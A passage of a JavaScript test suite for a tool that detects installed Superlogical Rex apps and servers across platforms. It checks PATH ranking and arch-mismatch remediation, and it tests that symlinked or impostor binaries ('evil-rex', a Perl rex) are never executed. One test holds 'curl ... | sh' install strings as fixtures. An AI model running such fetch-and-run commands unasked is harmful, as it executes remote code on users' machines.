        [plistPath]: `<?xml version="1.0"?><plist version="1.0"><dict><key>CFBundleIdentifier</key><string>com.superlogical.rex</string><key>CFBundleExecutable</key><string>Rex</string></dict></plist>`,
      },
    }),
    spawnSync: () => ({ status: 126, error: new Error('ENOEXEC'), stdout: '', stderr: '' }),
  });
  assert.equal(macRes.installed[0].companions[0].installed, true);
  assert.equal(macRes.installed[0].companions[0].archMismatch, true);
  assert.equal(macRes.installed[0].companions[0].version, null);

  // 3. Unknown-arch Windows candidate must NOT trigger shadowedNativePath recommendation
  const nativeServer = `${PF}\\Rex Server\\rex.exe`;
  const bundledServer = `${LAD}\\Superlogical\\Rex\\bin\\rex.exe`;
  const unknownShadowRes = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${LAD}\\Superlogical\\Rex\\bin;${PF}\\Rex Server`,
    hostArch: 'arm64',
    fs: makeVirtualFs([nativeServer, bundledServer]),
    readPeArch: (p) => (p === bundledServer ? 'x64' : null),
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({}),
  });
  assert.equal(unknownShadowRes.installed[0].companions[0].shadowedNativePath, undefined);
  assert.equal(unknownShadowRes.installed[0].companions[0].remediation, REX_WIN_WINGET_REMEDIATION);

  // 4. Debian copyright under noExec requires readable dpkg rex.list owning `/usr/bin/rex`
  const nonPkgNoExec = probeSuperlogicalRexBinary('/usr/local/bin/rex', {
    platform: 'linux',
    noExec: true,
    fs: makeVirtualFs(['/usr/local/bin/rex', '/var/lib/dpkg/info/rex.list', '/usr/share/doc/rex/copyright'], {
      contents: {
        '/var/lib/dpkg/info/rex.list': '/usr/bin/rex\n',
        '/usr/share/doc/rex/copyright': 'Copyright Superlogical',
      },
    }),
  });
  assert.equal(nonPkgNoExec.isSuperlogicalRex, false);
  const missingListNoExec = probeSuperlogicalRexBinary('/usr/bin/rex', {
    platform: 'linux',
    noExec: true,
    fs: makeVirtualFs(['/usr/bin/rex', '/usr/share/doc/rex/copyright'], {
      contents: { '/usr/share/doc/rex/copyright': 'Copyright Superlogical' },
    }),
  });
  assert.equal(missingListNoExec.isSuperlogicalRex, false, 'copyright without dpkg rex.list must not confirm identity');
  const pkgNoExec = probeSuperlogicalRexBinary('/usr/bin/rex', {
    platform: 'linux',
    noExec: true,
    fs: makeVirtualFs(['/usr/bin/rex', '/var/lib/dpkg/info/rex.list', '/usr/share/doc/rex/copyright'], {
      contents: {
        '/var/lib/dpkg/info/rex.list': '/usr/bin/rex\n',
        '/usr/share/doc/rex/copyright': 'Copyright Superlogical',
      },
    }),
  });
  assert.equal(pkgNoExec.isSuperlogicalRex, true);

  // 5. GUI arch finding (when both GUI and server are emulated) must NOT emit server MSI remediation
  const clientPath = `${PF}\\Superlogical\\Rex\\rexapp.exe`;
  const bothEmul = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    hostArch: 'arm64',
    fs: makeVirtualFs([clientPath, bundledServer]),
    readPeArch: () => 'x64',
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [clientPath]: '0.1.1', [bundledServer]: '1.0.2' }),
  });
  const diagBoth = runDoctorDiagnostics({
    harnesses: [],
    desktopInfo: bothEmul,
    detectDesktopApps: true,
    platform: 'win32',
    configFiles: [],
    pathEnv: '',
  });
  const guiFinding = diagBoth.items.find((it) => it.key === 'arch-app:superlogical-rex');
  const srvFinding = diagBoth.items.find((it) => it.key === 'arch-companion:superlogical-rex:rex-server');
  assert.ok(guiFinding && srvFinding);
  const guiSteps = buildArchRemediationSteps(guiFinding, 'Superlogical Rex', clientPath);
  const srvSteps = buildArchRemediationSteps(srvFinding, 'Superlogical Rex', bundledServer);
  assert.equal(guiSteps.some((s) => s.includes('Superlogical.RexServer')), false, 'GUI finding must not suggest server MSI');
  assert.equal(srvSteps.some((s) => s.includes('Superlogical.RexServer')), true, 'Server finding must suggest server MSI');
  // WinGet remediation steps must be separate commands (no `&&` that breaks PowerShell 5.1)
  assert.equal(srvSteps.some((s) => s.includes('&&')), false, 'remediation steps must not chain commands with &&');
  assert.ok(srvSteps.some((s) => s.includes(REX_WIN_WINGET_SOURCE_CMD)));
  assert.ok(srvSteps.some((s) => s.includes(REX_WIN_WINGET_INSTALL_CMD)));
});

test('#1018 round2 hardening: rejects project superlogical/rex PATH, respects macOS bundle rejection, preserves legacy Program Files rex.exe, enforces SIGKILL, selects WSL serverInstall, and verifies headless Linux/WSL install', async () => {
  // 1. Project directory named `superlogical/rex` on PATH must NEVER be executed
  let vendorLikeSpawned = false;
  const vendorRes = await scanDesktopApps({
    platform: 'linux',
    home: '/home/dev',
    catalog: [REX],
    desktopDirs: [],
    pathEnv: '/work/repo/superlogical/rex/bin',
    hostArch: 'x64',
    fs: makeVirtualFs(['/work/repo/superlogical/rex/bin/rex']),
    readElfArch: () => 'x64',
    spawnSync: () => {
      vendorLikeSpawned = true;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(vendorLikeSpawned, false, 'arbitrary PATH dir containing superlogical/rex must not be executed');
  assert.equal(vendorRes.installed.length, 0);

  // 2. Rejected macOS Rex.app (wrong CFBundleIdentifier) must NOT probe Contents/Helpers/rex
  const badApp = '/Applications/Rex.app';
  const badPlist = `${badApp}/Contents/Info.plist`;
  const badExec = `${badApp}/Contents/MacOS/Rex`;
  const badHelper = `${badApp}/Contents/Helpers/rex`;
  let badHelperSpawned = false;
  const badMacRes = scanMacDesktopApps({
    platform: 'darwin',
    home: '/Users/dev',
    catalog: [REX],
    appDirs: ['/Applications'],
    hostArch: 'arm64',
    readMachOArch: () => 'arm64',
    fs: makeVirtualFs([badPlist, badExec, badHelper], {
      dirs: {
        '/Applications': [{ name: 'Rex.app', isDirectory: () => true, isSymbolicLink: () => false }],
        [`${badApp}/Contents/MacOS`]: ['Rex'],
      },
      contents: {
        [badPlist]: `<?xml version="1.0"?><plist version="1.0"><dict><key>CFBundleIdentifier</key><string>com.unrelated.rex</string><key>CFBundleExecutable</key><string>Rex</string></dict></plist>`,
      },
    }),
    spawnSync: () => {
      badHelperSpawned = true;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(badHelperSpawned, false, 'helper inside a rejected macOS bundle must never be executed');
  assert.equal(badMacRes.installed.length, 0);

  // 3. Previously supported `%ProgramFiles%\Superlogical\Rex\bin\rex.exe` still detected as headless server
  const legacyPfServer = `${PF}\\Superlogical\\Rex\\bin\\rex.exe`;
  const pfServerRes = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    hostArch: 'arm64',
    fs: makeVirtualFs([legacyPfServer]),
    readPeArch: () => 'arm64',
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [legacyPfServer]: '1.0.2' }),
  });
  assert.equal(pfServerRes.installed.length, 1);
  assert.equal(pfServerRes.installed[0].headless, true);
  assert.equal(pfServerRes.installed[0].installPath, legacyPfServer);

  // 4. `spawnSync` probe passes `killSignal: 'SIGKILL'`
  let seenOpts = null;
  probeSuperlogicalRexBinary('/usr/bin/rex', {
    platform: 'linux',
    fs: makeVirtualFs(['/usr/bin/rex']),
    spawnSync: (_cmd, _args, opts) => {
      seenOpts = opts;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(seenOpts?.killSignal, 'SIGKILL');

  // 5. Native ARM64 binary NOT on PATH advises "Add" (not "Move") and names actual active dir
  const nativeServer = `${PF}\\Rex Server\\rex.exe`;
  const bundledServer = `${LAD}\\Superlogical\\Rex\\bin\\rex.exe`;
  const offPathShadow = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${LAD}\\Superlogical\\Rex\\bin`,
    hostArch: 'arm64',
    fs: makeVirtualFs([nativeServer, bundledServer]),
    readPeArch: (p) => (p === bundledServer ? 'x64' : 'arm64'),
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [bundledServer]: '1.0.2' }),
  });
  const offPathComp = offPathShadow.installed[0].companions[0];
  assert.match(offPathComp.remediation, /^Add /);
  assert.ok(offPathComp.remediation.includes(`${LAD}\\Superlogical\\Rex\\bin`));

  // 6. `resolveRegistryInstallAction` selects `serverInstall.wsl` when `isWsl: true`
  const wslOnlyEntry = {
    id: 'app-wsl-srv',
    name: 'WSL Server',
    platforms: ['wsl'],
    serverInstall: { linux: 'linux-cmd', wsl: 'wsl-specific-cmd' },
  };
  assert.equal(resolveRegistryInstallAction(wslOnlyEntry, 'app', { platform: 'linux', isWsl: true }).label, 'wsl-specific-cmd');
  assert.equal(resolveRegistryInstallAction(wslOnlyEntry, 'app', { platform: 'linux', isWsl: false }).label, 'linux-cmd');

  // 7. `findInstalledDesktopApp` rejects headless Rex server for GUI-only `app-superlogical-rex`,
  // while custom server-capable apps with `serverInstall.linux`/`wsl` accept headless verification on Linux/WSL
  const bundled = loadBundledRegistry();
  const rexReg = bundled.apps.find((a) => a.id === 'app-superlogical-rex');
  const rexSrvReg = bundled.utilities.find((u) => u.id === 'util-rex-server');
  const headlessScan = async () => ({ installed: [{ id: 'superlogical-rex', headless: true, installPath: '/usr/bin/rex', version: '1.0.2' }] });
  assert.equal(await findInstalledDesktopApp(rexReg, headlessScan, { platform: 'darwin', isWsl: false }), null);
  assert.equal(await findInstalledDesktopApp(rexReg, headlessScan, { platform: 'win32', isWsl: false }), null);
  assert.equal(await findInstalledDesktopApp(rexReg, headlessScan, { platform: 'linux', isWsl: false }), null);
  assert.ok(await findInstalledDesktopApp({ ...rexReg, serverInstall: { linux: REX_LINUX_INSTALL_CMD, wsl: REX_LINUX_INSTALL_CMD } }, headlessScan, { platform: 'linux', isWsl: false }));
  assert.ok(await findInstalledDesktopApp({ ...rexReg, serverInstall: { linux: REX_LINUX_INSTALL_CMD, wsl: REX_LINUX_INSTALL_CMD } }, headlessScan, { platform: 'linux', isWsl: true }));

  // 8. `resolveRegistryInstallAction` with WSL-only serverInstall selects WSL command on WSL for utilities too
  const wslRex = { ...rexSrvReg, serverInstall: { ...rexSrvReg.serverInstall, linux: 'curl -fsSL https://pkgs.superlogical.com/rex/install.sh | sh', wsl: 'curl -fsSL https://pkgs.superlogical.com/rex/wsl.sh | sh' } };
  assert.equal(resolveRegistryInstallAction(wslRex, 'utility', { platform: 'linux', isWsl: true }).label, 'curl -fsSL https://pkgs.superlogical.com/rex/wsl.sh | sh');
});

test('#1018 round3 hardening: checkout symlink rejection, neutral probe CWD, machine WinGet Packages, WinGet Links PATH ranking, Discover headless visibility, and virtual-fs host isolation', async () => {
  // 1. Symlink in ~/.local/bin/rex targeting active checkout or /private/tmp is NEVER executed
  let symlinkSpawned = 0;
  for (const target of ['/work/active-repo/evil-rex', '/private/tmp/evil-rex']) {
    const linkPath = '/home/dev/.local/bin/rex';
    const r = probeSuperlogicalRexBinary(linkPath, {
      platform: 'linux',
      cwd: '/work/active-repo',
      fs: makeVirtualFs([linkPath], { realpaths: { [linkPath]: target } }),
      spawnSync: () => {
        symlinkSpawned++;
        return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
      },
    });
    assert.equal(r.isSuperlogicalRex, false, `must reject symlink target ${target}`);
  }
  assert.equal(symlinkSpawned, 0, 'symlinks into checkout or /private/tmp must never execute');

  // 2. Ambiguous POSIX `rex version` probe runs with neutral CWD `/` (never project cwd with Rexfile)
  let probedCwd = null;
  probeSuperlogicalRexBinary('/usr/bin/rex', {
    platform: 'linux',
    cwd: '/work/project-with-rexfile',
    fs: makeVirtualFs(['/usr/bin/rex']),
    spawnSync: (_cmd, _args, opts) => {
      probedCwd = opts.cwd;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(probedCwd, '/', 'POSIX probe must run from neutral `/` CWD');

  // 3. Virtual filesystem without injected process runner never invokes real host binaries
  const virtNoRunner = probeSuperlogicalRexBinary('/usr/bin/rex', {
    platform: 'linux',
    fs: makeVirtualFs(['/usr/bin/rex']),
  });
  assert.equal(virtNoRunner.isSuperlogicalRex, false);

  // 4. Machine-scope `%ProgramFiles%\WinGet\Packages\Superlogical.RexServer_*\rex.exe` detected
  const machinePkgRoot = `${PF}\\WinGet\\Packages`;
  const machineDir = 'Superlogical.RexServer_Microsoft.Winget.Source_8wekyb3d8bbwe';
  const machineExe = `${machinePkgRoot}\\${machineDir}\\rex.exe`;
  const machineRes = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    hostArch: 'arm64',
    fs: makeVirtualFs([machineExe], { dirs: { [machinePkgRoot]: [machineDir] } }),
    readPeArch: () => 'arm64',
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [machineExe]: '1.0.2' }),
  });
  assert.equal(machineRes.installed.length, 1);
  assert.equal(machineRes.installed[0].installPath, machineExe);

  // 5. WinGet\Links\rex.exe symlink on PATH ahead of bundled x64 resolves canonical native target
  const linkDir = `${LAD}\\Microsoft\\WinGet\\Links`;
  const linkExe = `${linkDir}\\rex.exe`;
  const bundledExe = `${LAD}\\Superlogical\\Rex\\bin\\rex.exe`;
  const linkRankRes = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${linkDir};${LAD}\\Superlogical\\Rex\\bin`,
    hostArch: 'arm64',
    fs: makeVirtualFs([machineExe, bundledExe, linkExe], {
      dirs: { [machinePkgRoot]: [machineDir] },
      realpaths: { [linkExe]: machineExe },
    }),
    readPeArch: (p) => (p === bundledExe ? 'x64' : 'arm64'),
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [machineExe]: '1.0.2', [bundledExe]: '1.0.2' }),
  });
  assert.equal(linkRankRes.installed[0].companions[0].path, machineExe);
  assert.equal(linkRankRes.installed[0].companions[0].archMismatch, false);

  // 6. Headless standalone Windows server keeps `app-superlogical-rex` visible in Windows Discover (not hidden as GUI installed),
  // while marking `util-rex-server` as `alreadyInstalled: true` on Windows, Linux, and WSL
  const bundled = loadBundledRegistry();
  const headlessState = {
    harnesses: [],
    desktopInfo: { installed: [{ id: 'superlogical-rex', headless: true, installPath: `${PF}\\Rex Server\\rex.exe` }] },
    ecosystem: { mcpServers: [], skills: [], lsps: [] },
  };
  const winDisc = buildDiscoverCatalog(headlessState, { registry: bundled, platform: 'win32', isWsl: false, hostProbes: false });
  const linuxDisc = buildDiscoverCatalog(headlessState, { registry: bundled, platform: 'linux', isWsl: false, hostProbes: false });
  assert.equal(winDisc.some((it) => it.id === 'app-superlogical-rex'), true, 'Windows Discover must keep Rex GUI visible when only headless server is installed');
  assert.equal(winDisc.find((it) => it.id === 'util-rex-server')?.alreadyInstalled, true, 'Windows Discover marks util-rex-server installed when headless server is detected');
  assert.equal(linuxDisc.some((it) => it.id === 'app-superlogical-rex'), false, 'Linux Discover excludes desktop GUI app-superlogical-rex');
  assert.equal(linuxDisc.find((it) => it.id === 'util-rex-server')?.alreadyInstalled, true, 'Linux Discover marks util-rex-server installed when headless server is detected');

  // 7. macOS bundle helper symlink escaping outside Rex.app into /tmp or checkout is NEVER executed
  let escapedHelperCalls = 0;
  const escapedHelper = probeSuperlogicalRexBinary('/Applications/Rex.app/Contents/Helpers/rex', {
    platform: 'darwin',
    anchored: true,
    bundleRoot: '/Applications/Rex.app',
    cwd: '/work/active-repo',
    fs: makeVirtualFs(['/Applications/Rex.app/Contents/Helpers/rex', '/Applications/Rex.app'], {
      realpaths: {
        '/Applications/Rex.app': '/Applications/Rex.app',
        '/Applications/Rex.app/Contents/Helpers/rex': '/work/active-repo/evil-rex',
      },
    }),
    spawnSync: () => {
      escapedHelperCalls++;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(escapedHelperCalls, 0, 'escaped macOS bundle helper symlink must never execute');
  assert.equal(escapedHelper.isSuperlogicalRex, false);

  // 8. Windows junction/symlink escaping Rex install dir is NEVER executed
  let winEscapeCalls = 0;
  const winEscapePath = `${LAD}\\Superlogical\\Rex\\bin\\rex.exe`;
  const winEscape = probeSuperlogicalRexBinary(winEscapePath, {
    platform: 'win32',
    programFiles: PF,
    localAppData: LAD,
    anchored: true,
    fs: makeVirtualFs([winEscapePath], { realpaths: { [winEscapePath]: 'C:\\Temp\\evil.exe' } }),
    spawnSync: () => {
      winEscapeCalls++;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(winEscapeCalls, 0, 'Windows junction escaping Rex install root must never execute');
  assert.equal(winEscape.isSuperlogicalRex, false);

  // 9. Case-sensitive macOS bundle containment rejects sibling `rex.app` mismatch
  let caseSiblingCalls = 0;
  const caseSibling = probeSuperlogicalRexBinary('/Applications/Rex.app/Contents/Helpers/rex', {
    platform: 'darwin',
    anchored: true,
    bundleRoot: '/Applications/Rex.app',
    fs: makeVirtualFs(['/Applications/Rex.app/Contents/Helpers/rex', '/Applications/Rex.app'], {
      realpaths: {
        '/Applications/Rex.app': '/Applications/Rex.app',
        '/Applications/Rex.app/Contents/Helpers/rex': '/Applications/rex.app/Contents/Helpers/rex',
      },
    }),
    spawnSync: () => {
      caseSiblingCalls++;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(caseSiblingCalls, 0, 'case-different sibling bundle target must never execute');
  assert.equal(caseSibling.isSuperlogicalRex, false);

  // 10. Real os.tmpdir() target is rejected, and running from subdirectory of a .git checkout rejects sibling checkout targets
  let tmpOrRepoCalls = 0;
  const linkInHome = '/home/dev/.local/bin/rex';
  const tmpTarget = path.join(os.tmpdir(), 'rex-evil');
  const tmpRes = probeSuperlogicalRexBinary(linkInHome, {
    platform: 'linux',
    fs: makeVirtualFs([linkInHome], { realpaths: { [linkInHome]: tmpTarget } }),
    spawnSync: () => {
      tmpOrRepoCalls++;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(tmpRes.isSuperlogicalRex, false);
  const subRepoRes = probeSuperlogicalRexBinary(linkInHome, {
    platform: 'linux',
    cwd: '/work/myrepo/packages/sub',
    fs: makeVirtualFs([linkInHome, '/work/myrepo/.git'], {
      realpaths: { [linkInHome]: '/work/myrepo/other-pkg/rex' },
    }),
    spawnSync: () => {
      tmpOrRepoCalls++;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(subRepoRes.isSuperlogicalRex, false);
  assert.equal(tmpOrRepoCalls, 0);

  // 11. Running from $HOME (non-git) still permits real ~/.local/bin/rex
  const homeRunRes = probeSuperlogicalRexBinary(linkInHome, {
    platform: 'linux',
    home: '/home/dev',
    cwd: '/home/dev',
    fs: makeVirtualFs([linkInHome]),
    spawnSync: () => ({ status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' }),
  });
  assert.equal(homeRunRes.isSuperlogicalRex, true);

  // 12. Windows symlink targeting another user's AppData\Local\Superlogical\Rex\bin\rex.exe is rejected
  let otherUserWinCalls = 0;
  const otherUserWin = probeSuperlogicalRexBinary(`${LAD}\\Superlogical\\Rex\\bin\\rex.exe`, {
    platform: 'win32',
    programFiles: PF,
    localAppData: LAD,
    anchored: true,
    fs: makeVirtualFs([`${LAD}\\Superlogical\\Rex\\bin\\rex.exe`], {
      realpaths: { [`${LAD}\\Superlogical\\Rex\\bin\\rex.exe`]: 'C:\\Users\\other\\AppData\\Local\\Superlogical\\Rex\\bin\\rex.exe' },
    }),
    spawnSync: () => {
      otherUserWinCalls++;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(otherUserWinCalls, 0);
  assert.equal(otherUserWin.isSuperlogicalRex, false);

  // 13. POSIX PATH order selects `~/.local/bin/rex` ahead of `/usr/bin/rex` when `~/.local/bin` precedes `/usr/bin`
  const homeRex = '/home/dev/.local/bin/rex';
  const pathOrderRes = await scanDesktopApps({
    platform: 'linux',
    home: '/home/dev',
    catalog: [REX],
    desktopDirs: [],
    pathEnv: '/home/dev/.local/bin:/usr/bin',
    hostArch: 'arm64',
    fs: makeVirtualFs([homeRex, '/usr/bin/rex']),
    readElfArch: (p) => (p === homeRex ? 'x64' : 'arm64'),
    spawnSync: () => ({ status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' }),
  });
  assert.equal(pathOrderRes.installed[0].installPath, homeRex);
  assert.equal(pathOrderRes.installed[0].arch, 'x64');
});

// ── 6. util-rex-server utility scanning (Windows/Linux/WSL), Perl disambiguation, & TUI surfacing ──

test('#1018 util-rex-server: scanInstalledUtilities & scanInstalledUtilitiesAsync detect Windows standalone/bundled/WinGet/shadowed rex.exe with arch mismatch and `rex version` probing', async () => {
  const bundled = loadBundledRegistry();
  const rexUtilEntry = bundled.utilities.find((u) => u.id === 'util-rex-server');
  assert.ok(rexUtilEntry);
  const reg = { utilities: [rexUtilEntry] };
  const bundledServer = `${LAD}\\Superlogical\\Rex\\bin\\rex.exe`;
  const nativeServer = `${PF}\\Rex Server\\rex.exe`;
  const spawnCalls = [];

  // 1. Sync scan: system-protected %ProgramFiles%\Rex Server\rex.exe probes `rex.exe version` (never `--version`),
  // while user-writable %LOCALAPPDATA%\Superlogical\Rex\bin\rex.exe is detect-only (never executed) with full arch mismatch reporting
  const sysRows = scanInstalledUtilities({
    registry: reg,
    onlyIds: ['util-rex-server'],
    platform: 'win32',
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${PF}\\Rex Server`,
    hostArch: 'arm64',
    fs: makeVirtualFs([nativeServer]),
    readPeArch: () => 'x64',
    spawnSync: (cmd, args) => {
      spawnCalls.push({ cmd, args });
      return { status: 0, stdout: 'rex 1.0.2-preview.3\napi: revision 12\n', stderr: '' };
    },
  });
  assert.equal(sysRows.length, 1);
  assert.equal(sysRows[0].installed, true);
  assert.equal(sysRows[0].activePath, nativeServer);
  assert.equal(sysRows[0].version, '1.0.2-preview.3');
  assert.equal(sysRows[0].archMismatch, true);
  assert.deepEqual(spawnCalls, [{ cmd: nativeServer, args: ['version'] }]);

  const userSpawnCalls = [];
  const syncRows = scanInstalledUtilities({
    registry: reg,
    onlyIds: ['util-rex-server'],
    platform: 'win32',
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${LAD}\\Superlogical\\Rex\\bin`,
    hostArch: 'arm64',
    fs: makeVirtualFs([bundledServer]),
    readPeArch: () => 'x64',
    spawnSync: (cmd, args) => {
      userSpawnCalls.push({ cmd, args });
      return { status: 0, stdout: 'rex 1.0.2-preview.3\napi: revision 12\n', stderr: '' };
    },
  });
  assert.equal(syncRows.length, 1);
  const uSync = syncRows[0];
  assert.equal(uSync.id, 'util-rex-server');
  assert.equal(uSync.installed, true);
  assert.equal(uSync.activePath, bundledServer);
  assert.equal(uSync.inPath, true);
  assert.equal(uSync.version, null);
  assert.equal(uSync.arch, 'x64');
  assert.equal(uSync.hostArch, 'arm64');
  assert.equal(uSync.archStatus, 'emulated');
  assert.equal(uSync.archMismatch, true);
  assert.ok(uSync.archNote.includes(REX_WIN_WINGET_INSTALL_CMD));
  assert.ok(uSync.archNote.includes(REX_DOCS_URL));
  assert.equal(uSync.docsUrl, REX_DOCS_URL);
  assert.deepEqual(userSpawnCalls, [], 'user-writable %LOCALAPPDATA% rex.exe must not be executed during utility scan');

  // 2. Async scan with onlyInstalled: true + PATH shadowing (bundled x64 ahead of native ARM64)
  const asyncRows = await scanInstalledUtilitiesAsync({
    registry: reg,
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'win32',
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${LAD}\\Superlogical\\Rex\\bin;${PF}\\Rex Server`,
    hostArch: 'arm64',
    fs: makeVirtualFs([bundledServer, nativeServer]),
    readPeArch: (p) => (p === bundledServer ? 'x64' : 'arm64'),
    spawnSync: () => ({ status: 0, stdout: 'rex 1.0.2-preview.3\napi: revision 12\n', stderr: '' }),
  });
  assert.equal(asyncRows.length, 1);
  assert.equal(asyncRows[0].activePath, bundledServer);
  assert.equal(asyncRows[0].archMismatch, true);
  assert.equal(asyncRows[0].shadowedNativePath, nativeServer);
  assert.match(asyncRows[0].archNote, /shadows native ARM64 Rex Server/i);

  // 3. Unified installed rows + TUI Master & Inspector render util-rex-server arch mismatch + docsUrl
  const unified = buildUnifiedInstalledRows({ harnesses: [], desktopInfo: { installed: [] }, utilities: asyncRows });
  assert.equal(unified.length, 1);
  assert.equal(unified[0].id, 'util-rex-server');
  assert.equal(unified[0].hasIssue, true);

  const tuiState = createInitialTuiState({
    tab: 0,
    harnesses: [],
    desktopInfo: { installed: [] },
    utilities: asyncRows,
  });
  const utilItem = { ...asyncRows[0], itemKind: 'utility', installedVersion: asyncRows[0].version, hasIssue: true };
  const masterPlain = stripAnsi(buildMasterPanel(tuiState, 90, 20).join('\n'));
  assert.ok(masterPlain.includes('x64!'), `Master panel must flag util-rex-server arch mismatch:\n${masterPlain}`);
  const inspectorPlain = stripAnsi(buildInspectorPanel(tuiState, 90, 32, { itemOverride: utilItem }).join('\n')).replace(/[│╭╮╰╯─]/g, ' ').replace(/\s+/g, ' ');
  assert.ok(inspectorPlain.includes('x64 (emulated'), inspectorPlain);
  assert.ok(inspectorPlain.includes(REX_DOCS_URL), inspectorPlain);
});

test('#1018 util-rex-server: Linux/WSL scan verifies Superlogical /usr/bin/rex via `rex version` and explicitly rejects Perl (R)?ex', async () => {
  const bundled = loadBundledRegistry();
  const rexUtilEntry = bundled.utilities.find((u) => u.id === 'util-rex-server');
  const reg = { utilities: [rexUtilEntry] };
  const calls = [];

  const superlogicalRows = await scanInstalledUtilitiesAsync({
    registry: reg,
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'linux',
    isWsl: true,
    homeDir: '/home/dev',
    pathEnv: '/usr/bin:/usr/local/bin',
    hostArch: 'x64',
    fs: makeVirtualFs(['/usr/bin/rex']),
    readElfArch: () => 'x64',
    spawnSync: (cmd, args) => {
      calls.push({ cmd, args });
      return { status: 0, stdout: 'rex 1.0.2-preview.3\napi: revision 12\n', stderr: '' };
    },
  });
  assert.equal(superlogicalRows.length, 1);
  assert.equal(superlogicalRows[0].installed, true);
  assert.equal(superlogicalRows[0].activePath, '/usr/bin/rex');
  assert.equal(superlogicalRows[0].version, '1.0.2-preview.3');
  assert.equal(superlogicalRows[0].arch, 'x64');
  assert.equal(superlogicalRows[0].archMismatch, false);
  assert.deepEqual(calls, [{ cmd: '/usr/bin/rex', args: ['version'] }]);

  // Perl (R)?ex at /usr/bin/rex must be rejected (installed: false) and never executed when shebang is Perl
  let perlSpawned = false;
  const perlRows = await scanInstalledUtilitiesAsync({
    registry: reg,
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'linux',
    isWsl: false,
    homeDir: '/home/dev',
    pathEnv: '/usr/bin',
    hostArch: 'x64',
    fs: makeVirtualFs(['/usr/bin/rex'], {
      contents: { '/usr/bin/rex': '#!/usr/bin/perl\nuse Rex::CLI;\n' },
    }),
    spawnSync: () => {
      perlSpawned = true;
      return { status: 0, stdout: '(R)?ex 1.14.3\n', stderr: '' };
    },
  });
  assert.equal(perlSpawned, false);
  assert.equal(perlRows.length, 0);
});

test('#1018 codex review hardening: install-verify Perl precedence, safeProbeEnv forwarding, non-git cwd exclusion, sandbox containment, first-PATH inPath, async osPkg ownership, and desktop fallback', async () => {
  const bundled = loadBundledRegistry();
  const rexUtilEntry = bundled.utilities.find((u) => u.id === 'util-rex-server');
  const reg = { utilities: [rexUtilEntry] };

  // 1 & 5. Perl /usr/bin/rex precedes Superlogical /usr/local/bin/rex on PATH:
  // - verifyInstalledTarget selects Superlogical /usr/local/bin/rex (never Perl /usr/bin/rex) and reports onPath: false
  // - scanInstalledUtilitiesAsync detects /usr/local/bin/rex with inPath: false
  const dualFs = makeVirtualFs(['/usr/bin/rex', '/usr/local/bin/rex'], {
    contents: { '/usr/bin/rex': '#!/usr/bin/perl\nuse Rex::CLI;\n' },
  });
  const probedBins = [];
  const probedEnvs = [];
  const verifyRes = await verifyInstalledTarget(
    { ...rexUtilEntry, discoverKind: 'utility' },
    {
      platform: 'linux',
      isWin: false,
      env: { PATH: '/usr/bin:/usr/local/bin' },
      fs: dualFs,
      spawnSync: (cmd, args, opts) => {
        probedBins.push({ cmd, args });
        probedEnvs.push(opts?.env || null);
        return { status: 0, stdout: 'rex 1.0.2-preview.3\napi: revision 12\n', stderr: '' };
      },
    }
  );
  assert.equal(verifyRes.verified, true);
  assert.equal(verifyRes.binaryPath, '/usr/local/bin/rex');
  assert.equal(verifyRes.onPath, false);
  assert.equal(verifyRes.version, '1.0.2-preview.3');
  assert.deepEqual(probedBins, [{ cmd: '/usr/local/bin/rex', args: ['version'] }]);

  // 2. Async utility scan passes safeProbeEnv (excluding project checkout dir from PATH) and flags inPath: false when Perl precedes Superlogical Rex
